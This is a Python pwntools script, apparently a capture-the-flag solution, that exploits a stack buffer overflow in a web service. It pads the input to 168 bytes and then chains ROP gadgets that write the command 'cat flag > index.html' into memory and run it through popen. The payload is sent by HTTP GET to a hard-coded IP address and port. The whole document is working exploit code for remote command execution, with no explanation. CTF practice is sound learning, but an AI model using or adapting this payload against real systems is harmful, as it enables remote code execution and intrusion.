#!/usr/bin/env python3
from pwn import *
import requests

context.terminal = ['tmux', 'splitw', '-h']
context(arch='amd64', os='linux', log_level='debug')

mov_rdi_rdx = 0x0000000000442163
rdi=0x0000000000402c1c
rsi=0x0000000000402e88
rdx=0x000000000040add0
rax=0x0000000000407d2e
bss=0x513460+0x100
ret=0x401F7A
popen=0x41B450
syscall=0x0000000000425246

cmd=b"cat flag > index.html\x00".ljust(24, b"\x00")
payload = b'A' * 168
for i in range(0, 24, 8):
    payload += p64(rdi) + p64(bss + i)
    payload += p64(rdx) + cmd[i:i+8]
    payload += p64(mov_rdi_rdx)
payload+=p64(rdi)+p64(bss+0x100)+p64(rdx)+b'r\x00\x00\x00\x00\x00\x00\x00'+p64(mov_rdi_rdx)
payload+=p64(rdi)+p64(bss)+p64(rsi)+p64(bss+0x100)+p64(ret)+p64(popen)+p64(rax)+p64(0x3c)+p64(syscall)

print(len(payload))

r = requests.get(
    'http://115.231.235.113:30028/',
    params={'name': payload, 'len': len(payload)},
    headers={'Connection': 'close'},
    timeout=3,
)